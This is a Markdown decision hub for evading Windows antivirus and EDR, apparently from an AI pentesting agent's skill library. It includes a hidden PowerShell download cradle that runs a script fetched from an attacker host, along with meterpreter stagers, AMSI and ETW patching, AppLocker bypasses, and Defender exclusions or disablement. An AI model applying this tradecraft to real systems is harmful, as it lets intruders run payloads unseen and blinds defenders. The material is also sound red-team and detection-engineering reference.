# Windows AV/EDR Evasion — Decision Hub

Decision hub for "AV is in the way" — applies to any payload (privesc exploit, credential dumper, enumeration binary, pivot client, operator implant), not just C2 tooling. **Lab/CTF vs real EDR:** what beats stock Defender is often not enough against a tuned EDR; in a lab the bar is usually just on-write disk scanning, which in-memory execution clears. Deep dives: `references/windows-evasion-loaders.md` (donut, LOLBins, AMSI/ETW, unhooking, syscalls), `references/windows-evasion-syscalls.md` (injection primitives, Sysmon, laundering), `references/windows-evasion-policy.md` (AppLocker/CLM, on-disk hygiene, BYOVD). Linux: `skill_ref('linux-host-methodology', 'linux-evasion')`.

## What real EDR actually sees (and what you can and can't evade)

A modern EDR agent collects from three layers:

| Layer | What it is | Can userland evasion beat it? |
|---|---|---|
| **Userland hooks** | The EDR patches its DLL into ntdll's exported functions (`NtAllocateVirtualMemory`, `NtWriteVirtualMemory`, …) and intercepts the calls | **Yes** — syscalls and unhooking (`references/windows-evasion-loaders.md`) skip the hook entirely |
| **ETW / telemetry** | PowerShell script-block logging, .NET assembly-load events, Sysmon, sensor ETW providers | **Partially** — per-process ETW patches (`references/windows-evasion-loaders.md` § ETW bypass) blind your own process; kernel-mode ETW providers stay live |
| **Kernel callbacks** | `PsSetCreateProcessNotifyRoutine`, ObRegisterCallbacks, minifilters — the driver sees every process/file/registry operation | **No** — not from userland, full stop. Every process you spawn, every file you write is *seen*; the game is to make what it sees look benign, not invisible |

Userland evasion makes your *API calls* invisible to hooks and your *process's*
ETW quiet, but process creation, image loads, and file writes remain visible to
the sensor. Pick primitives whose visible telemetry is boring (LOLBins,
plausible parents, backed memory) rather than exotic (self-injected RWX from
unbacked memory), and do as little as possible.

## Identify what's running first

Know the product first: `references/windows-discovery.md` → AV/EDR Identification (Linux: `skill_ref('linux-host-methodology', 'linux-discovery')`). Stock Defender falls to plain in-memory execution; a tuned EDR needs the tradecraft below.

## Run in-memory first — don't write to disk

Run the payload **in-memory / fileless** — never touch disk. Against stock Defender in a lab this is usually enough on its own. Pick by what the payload already is:

- **PowerShell download-cradle** — `powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER_IP:PORT/s.ps1')"`
  — the script runs in memory, nothing lands on disk. (AMSI still inspects the script
  content — see `references/windows-evasion-loaders.md` § AMSI bypass.)
- **Already a .NET assembly** — run it directly, no conversion:
  `[Reflection.Assembly]::Load($bytes)` (PowerShell) or a C2 `execute-assembly`
  (Sliver/Cobalt).
- **A native EXE/DLL you want fileless** — use **donut** to convert it to shellcode (see
  `references/windows-evasion-loaders.md` § donut), then run with an in-memory loader / process injection / a C2
  `execute-shellcode`.
- **In-memory C2 stagers** — MSF `windows/x64/meterpreter_reverse_https` (staged,
  memory-resident), Sliver in-memory beacons — the implant never touches disk.

## Decision flowchart

```
Payload blocked by AV?
├─ Can it run in-memory? (cradle / execute-assembly / donut+loader)
│  ├─ Yes → Run in-memory.
│  │  └─ Stock Defender only? Done. Real EDR? →
│  │     ├─ Syscall-based loader (indirect) + local-thread exec → `references/windows-evasion-loaders.md` § Direct and indirect syscalls / `references/windows-evasion-syscalls.md` § Detection-aware execution primitives.
│  │     ├─ ETW patch (own process) + boring parent/cmdline → `references/windows-evasion-loaders.md` § ETW bypass / `references/windows-evasion-syscalls.md` § Sysmon awareness.
│  │     └─ (kernel callbacks still see everything — make the story boring, not invisible)
│  └─ AMSI blocks the script content?
│     ├─ Switch to compiled (msbuild/execute-assembly) → Done.
│     └─ Patch AMSI — one-liner signatured? vary obfuscation / offset / crash-it-closed → Retry.
├─ Execution policy blocks it? (AppLocker / CLM / ASR rules)
│  ├─ Writable allowed path or LOLBin proxy → Move/proxy and retry.
│  ├─ ASR rule blocked the LOLBin shape? → pick a primitive the rule doesn't describe → Retry.
│  └─ CLM? → PS v2 / PowerShdll / MSBuild inline C# → Retry.
└─ Must land on disk?
   ├─ Strip PDB path + metadata, plausible name/version/icon → sleep-gate vs cloud detonation → Drop → Run.
   ├─ Add exclusion path (quieter) → Drop binary → Run.
   └─ Disable Defender (loud, gated) → `references/windows-av-disablement.md`.
      (EDR agent tampering / BYOVD — flag + sign-off first, usually "don't" → `references/windows-evasion-policy.md` § EDR agent tampering & BYOVD.)
```

## Next steps

- The payload now runs → resume the step it was blocking: `references/windows-privesc.md` (escalation tooling), `references/windows-cred-stores.md` / `skill_ref('linux-host-methodology', 'linux-cred-stores')` (harvest tooling), or `skill_ref('internal-methodology', 'pivot-ligolo-chisel')` (pivot agents).
- Only the gated tier (Defender disablement, EDR tampering/BYOVD) is left → flag the exact action for operator sign-off first; after approval `references/windows-av-disablement.md` holds the disablement detail.
- The same control still blocks after the layers above → `record_deadend` naming the control, the layers tried and the failure signature (`structural` or `transient`); hand back that narrow result, not a general "evasion fails".
